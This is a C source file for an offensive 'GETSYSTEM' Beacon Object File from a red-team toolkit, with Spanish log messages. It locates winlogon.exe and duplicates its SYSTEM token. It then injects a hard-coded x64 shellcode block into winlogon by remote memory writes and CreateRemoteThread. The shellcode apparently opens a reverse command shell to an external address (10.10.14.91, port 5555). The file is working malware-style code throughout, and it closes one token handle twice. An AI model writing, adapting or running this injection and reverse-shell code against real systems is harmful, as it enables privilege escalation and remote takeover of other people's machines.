/*
	This file is part of Black Basalt Beacon.

	Black Basalt Beacon Object file prot is not free software: 
	you can't redistribute it and/or modify
	it under the terms of our private License as published by
	the LazyOwn RedTeam, either version 1 of the License, or
	(at your option) any later version.

	Black Basalt Beacon BOF LazyLoader is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	License for more details.

	You should have received a copy of the icense
	along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>.

	Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
*/
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// Solo símbolos que SÍ están en g_symbol_table estándar
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_CloseHandle;

#define TH32CS_SNAPPROCESS 0x00000002

typedef struct tagPROCESSENTRY32 {
    DWORD dwSize;
    DWORD cntUsage;
    DWORD th32ProcessID;
    ULONG_PTR th32DefaultHeapID;
    DWORD th32ModuleID;
    DWORD cntThreads;
    DWORD th32ParentProcessID;
    LONG pcPriClassBase;
    DWORD dwFlags;
    CHAR szExeFile[MAX_PATH];
} PROCESSENTRY32, *LPPROCESSENTRY32;

static int my_stricmp(const char* s1, const char* s2) {
    char c1, c2;
    while (*s1 && *s2) {
        c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
        c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
        if (c1 != c2) break;
        s1++; s2++;
    }
    c1 = (*s1 >= 'A' && *s1 <= 'Z') ? (*s1 + 32) : *s1;
    c2 = (*s2 >= 'A' && *s2 <= 'Z') ? (*s2 + 32) : *s2;
    return (int)c1 - (int)c2;
}

void go(char *args, int alen) {
    BeaconPrintf(CALLBACK_OUTPUT, "[GETSYSTEM][*] Iniciando escalada a SYSTEM...\n");

    // Resolución de símbolos garantizados
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;
    BOOL (WINAPI *pCloseHandle)(HANDLE) = (BOOL(WINAPI*)(HANDLE))__imp_CloseHandle;

    if (!pLoadLibraryA || !pGetProcAddress || !pCloseHandle) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] APIs críticas no disponibles\n");
        return;
    }

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hKernel32 || !hAdvapi32) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] No se cargaron kernel32.dll o advapi32.dll\n");
        return;
    }

    // Resolver APIs de Toolhelp desde kernel32.dll
    typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot_t)(DWORD, DWORD);
    typedef BOOL (WINAPI *pProcess32First_t)(HANDLE, LPPROCESSENTRY32);
    typedef BOOL (WINAPI *pProcess32Next_t)(HANDLE, LPPROCESSENTRY32);
    typedef HANDLE (WINAPI *pOpenProcess_t)(DWORD, BOOL, DWORD);
    typedef BOOL (WINAPI *pOpenProcessToken_t)(HANDLE, DWORD, PHANDLE);
    typedef BOOL (WINAPI *pDuplicateTokenEx_t)(HANDLE, DWORD, LPSECURITY_ATTRIBUTES, SECURITY_IMPERSONATION_LEVEL, TOKEN_TYPE, PHANDLE);
    typedef BOOL (WINAPI *pGetTokenInformation_t)(HANDLE, TOKEN_INFORMATION_CLASS, LPVOID, DWORD, PDWORD);
    typedef PUCHAR (WINAPI *pGetSidSubAuthorityCount_t)(PSID);
    typedef DWORD* (WINAPI *pGetSidSubAuthority_t)(PSID, DWORD);
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);

    pCreateToolhelp32Snapshot_t pCreateToolhelp32Snapshot = (pCreateToolhelp32Snapshot_t)pGetProcAddress(hKernel32, "CreateToolhelp32Snapshot");
    pProcess32First_t pProcess32First = (pProcess32First_t)pGetProcAddress(hKernel32, "Process32First");
    pProcess32Next_t pProcess32Next = (pProcess32Next_t)pGetProcAddress(hKernel32, "Process32Next");
    pOpenProcess_t pOpenProcess = (pOpenProcess_t)pGetProcAddress(hKernel32, "OpenProcess");
    pGetTokenInformation_t pGetTokenInformation = (pGetTokenInformation_t)pGetProcAddress(hAdvapi32, "GetTokenInformation");
    pGetSidSubAuthorityCount_t pGetSidSubAuthorityCount = (pGetSidSubAuthorityCount_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthorityCount");
    pGetSidSubAuthority_t pGetSidSubAuthority = (pGetSidSubAuthority_t)pGetProcAddress(hAdvapi32, "GetSidSubAuthority");
    pVirtualAlloc_t pVirtualAlloc = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");

    pOpenProcessToken_t pOpenProcessToken = (pOpenProcessToken_t)pGetProcAddress(hAdvapi32, "OpenProcessToken");
    pDuplicateTokenEx_t pDuplicateTokenEx = (pDuplicateTokenEx_t)pGetProcAddress(hAdvapi32, "DuplicateTokenEx");

    if (!pCreateToolhelp32Snapshot || !pProcess32First || !pProcess32Next ||
        !pOpenProcess || !pOpenProcessToken || !pDuplicateTokenEx ||
        !pGetTokenInformation || !pGetSidSubAuthorityCount || !pGetSidSubAuthority ||
        !pVirtualAlloc || !pVirtualFree) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] Falta una o más APIs requeridas\n");
        return;
    }

    // Buscar winlogon.exe
    DWORD winlogon_pid = 0;
    HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] CreateToolhelp32Snapshot falló\n");
        return;
    }

    PROCESSENTRY32 pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32);
    if (pProcess32First(hSnap, &pe32)) {
        do {
            if (pe32.th32ProcessID <= 4) continue;
            if (my_stricmp(pe32.szExeFile, "winlogon.exe") == 0) {
                winlogon_pid = pe32.th32ProcessID;
                break;
            }
        } while (pProcess32Next(hSnap, &pe32));
    }
    pCloseHandle(hSnap);

    if (winlogon_pid == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] No se encontró winlogon.exe\n");
        return;
    }

    // Abrir winlogon.exe
    HANDLE hProcess = pOpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogon_pid);
    if (!hProcess) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] OpenProcess falló\n");
        return;
    }

    // Obtener token
    HANDLE hToken = NULL;
    if (!pOpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken)) {
        pCloseHandle(hProcess);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] OpenProcessToken falló\n");
        return;
    }
    pCloseHandle(hProcess);

    // Duplicar token como primario
    HANDLE hPrimaryToken = NULL;
    if (!pDuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hPrimaryToken)) {
        pCloseHandle(hToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] DuplicateTokenEx falló\n");
        return;
    }
    pCloseHandle(hToken);

    // Validar que es SYSTEM (RID = 18)
    DWORD dwSize = 0;
    pGetTokenInformation(hPrimaryToken, TokenUser, NULL, 0, &dwSize);
    if (dwSize == 0) {
        pCloseHandle(hPrimaryToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] GetTokenInformation tamaño 0\n");
        return;
    }

    void* pBuf = pVirtualAlloc(NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pBuf) {
        pCloseHandle(hPrimaryToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] VirtualAlloc para token falló\n");
        return;
    }

    if (!pGetTokenInformation(hPrimaryToken, TokenUser, pBuf, dwSize, &dwSize)) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] GetTokenInformation falló\n");
        return;
    }

    TOKEN_USER* pTokenUser = (TOKEN_USER*)pBuf;
    PSID pSid = pTokenUser->User.Sid;
    PUCHAR pCount = pGetSidSubAuthorityCount(pSid);
    if (!pCount || *pCount < 1) {
        pVirtualFree(pBuf, 0, MEM_RELEASE);
        pCloseHandle(hPrimaryToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] SID inválido\n");
        return;
    }

    DWORD* pRid = pGetSidSubAuthority(pSid, *pCount - 1);
    BOOL isSystem = (pRid && *pRid == 18);

    pVirtualFree(pBuf, 0, MEM_RELEASE);
    pCloseHandle(hPrimaryToken);

    if (!isSystem) {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] Token NO es de SYSTEM (RID != 18)\n");
        return;
    }
    // Inyectar en winlogon.exe directamente
    typedef LPVOID (WINAPI *pVirtualAllocEx_t)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pWriteProcessMemory_t)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
    typedef HANDLE (WINAPI *pCreateRemoteThread_t)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);

    pVirtualAllocEx_t pVirtualAllocEx = (pVirtualAllocEx_t)pGetProcAddress(hKernel32, "VirtualAllocEx");
    pWriteProcessMemory_t pWriteProcessMemory = (pWriteProcessMemory_t)pGetProcAddress(hKernel32, "WriteProcessMemory");
    pCreateRemoteThread_t pCreateRemoteThread = (pCreateRemoteThread_t)pGetProcAddress(hKernel32, "CreateRemoteThread");

    if (!pVirtualAllocEx || !pWriteProcessMemory || !pCreateRemoteThread) {
        pCloseHandle(hPrimaryToken);
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] APIs de inyección no disponibles\n");
        return;
    }

    hProcess = pOpenProcess(MAXIMUM_ALLOWED, FALSE, winlogon_pid);
    if (hProcess) {
        unsigned char shellcode[] = {0xfc,0x48,0x83,0xe4,0xf0,0xe8,0xc0,0x00,0x00,
            0x00,0x41,0x51,0x41,0x50,0x52,0x51,0x56,0x48,0x31,0xd2,0x65,
            0x48,0x8b,0x52,0x60,0x48,0x8b,0x52,0x18,0x48,0x8b,0x52,0x20,
            0x48,0x8b,0x72,0x50,0x48,0x0f,0xb7,0x4a,0x4a,0x4d,0x31,0xc9,
            0x48,0x31,0xc0,0xac,0x3c,0x61,0x7c,0x02,0x2c,0x20,0x41,0xc1,
            0xc9,0x0d,0x41,0x01,0xc1,0xe2,0xed,0x52,0x41,0x51,0x48,0x8b,
            0x52,0x20,0x8b,0x42,0x3c,0x48,0x01,0xd0,0x8b,0x80,0x88,0x00,
            0x00,0x00,0x48,0x85,0xc0,0x74,0x67,0x48,0x01,0xd0,0x50,0x8b,
            0x48,0x18,0x44,0x8b,0x40,0x20,0x49,0x01,0xd0,0xe3,0x56,0x48,
            0xff,0xc9,0x41,0x8b,0x34,0x88,0x48,0x01,0xd6,0x4d,0x31,0xc9,
            0x48,0x31,0xc0,0xac,0x41,0xc1,0xc9,0x0d,0x41,0x01,0xc1,0x38,
            0xe0,0x75,0xf1,0x4c,0x03,0x4c,0x24,0x08,0x45,0x39,0xd1,0x75,
            0xd8,0x58,0x44,0x8b,0x40,0x24,0x49,0x01,0xd0,0x66,0x41,0x8b,
            0x0c,0x48,0x44,0x8b,0x40,0x1c,0x49,0x01,0xd0,0x41,0x8b,0x04,
            0x88,0x48,0x01,0xd0,0x41,0x58,0x41,0x58,0x5e,0x59,0x5a,0x41,
            0x58,0x41,0x59,0x41,0x5a,0x48,0x83,0xec,0x20,0x41,0x52,0xff,
            0xe0,0x58,0x41,0x59,0x5a,0x48,0x8b,0x12,0xe9,0x57,0xff,0xff,
            0xff,0x5d,0x49,0xbe,0x77,0x73,0x32,0x5f,0x33,0x32,0x00,0x00,
            0x41,0x56,0x49,0x89,0xe6,0x48,0x81,0xec,0xa0,0x01,0x00,0x00,
            0x49,0x89,0xe5,0x49,0xbc,0x02,0x00,0x15,0xb3,0x0a,0x0a,0x0e,
            0x5b,0x41,0x54,0x49,0x89,0xe4,0x4c,0x89,0xf1,0x41,0xba,0x4c,
            0x77,0x26,0x07,0xff,0xd5,0x4c,0x89,0xea,0x68,0x01,0x01,0x00,
            0x00,0x59,0x41,0xba,0x29,0x80,0x6b,0x00,0xff,0xd5,0x50,0x50,
            0x4d,0x31,0xc9,0x4d,0x31,0xc0,0x48,0xff,0xc0,0x48,0x89,0xc2,
            0x48,0xff,0xc0,0x48,0x89,0xc1,0x41,0xba,0xea,0x0f,0xdf,0xe0,
            0xff,0xd5,0x48,0x89,0xc7,0x6a,0x10,0x41,0x58,0x4c,0x89,0xe2,
            0x48,0x89,0xf9,0x41,0xba,0x99,0xa5,0x74,0x61,0xff,0xd5,0x48,
            0x81,0xc4,0x40,0x02,0x00,0x00,0x49,0xb8,0x63,0x6d,0x64,0x00,
            0x00,0x00,0x00,0x00,0x41,0x50,0x41,0x50,0x48,0x89,0xe2,0x57,
            0x57,0x57,0x4d,0x31,0xc0,0x6a,0x0d,0x59,0x41,0x50,0xe2,0xfc,
            0x66,0xc7,0x44,0x24,0x54,0x01,0x01,0x48,0x8d,0x44,0x24,0x18,
            0xc6,0x00,0x68,0x48,0x89,0xe6,0x56,0x50,0x41,0x50,0x41,0x50,
            0x41,0x50,0x49,0xff,0xc0,0x41,0x50,0x49,0xff,0xc8,0x4d,0x89,
            0xc1,0x4c,0x89,0xc1,0x41,0xba,0x79,0xcc,0x3f,0x86,0xff,0xd5,
            0x48,0x31,0xd2,0x48,0xff,0xca,0x8b,0x0e,0x41,0xba,0x08,0x87,
            0x1d,0x60,0xff,0xd5,0xbb,0xf0,0xb5,0xa2,0x56,0x41,0xba,0xa6,
            0x95,0xbd,0x9d,0xff,0xd5,0x48,0x83,0xc4,0x28,0x3c,0x06,0x7c,
            0x0a,0x80,0xfb,0xe0,0x75,0x05,0xbb,0x47,0x13,0x72,0x6f,0x6a,
            0x00,0x59,0x41,0x89,0xda,0xff,0xd5};

        LPVOID pRemote = pVirtualAllocEx(hProcess, NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (pRemote) {
            if (pWriteProcessMemory(hProcess, pRemote, shellcode, sizeof(shellcode), NULL)) {
                if (pCreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pRemote, NULL, 0, NULL)) {
                    BeaconPrintf(CALLBACK_OUTPUT, "[GETSYSTEM][+] Shellcode inyectado en winlogon.exe (PID: %lu)\n", winlogon_pid);
                } else {
                    BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] CreateRemoteThread falló\n");
                }
            } else {
                BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] WriteProcessMemory falló\n");
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] VirtualAllocEx falló\n");
        }
        pCloseHandle(hProcess);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[GETSYSTEM][-] No se pudo abrir winlogon.exe para inyección\n");
    }

    pCloseHandle(hPrimaryToken);
    
    BeaconPrintf(CALLBACK_OUTPUT, "[GETSYSTEM][+] ¡Token de SYSTEM válido obtenido!\n");
}
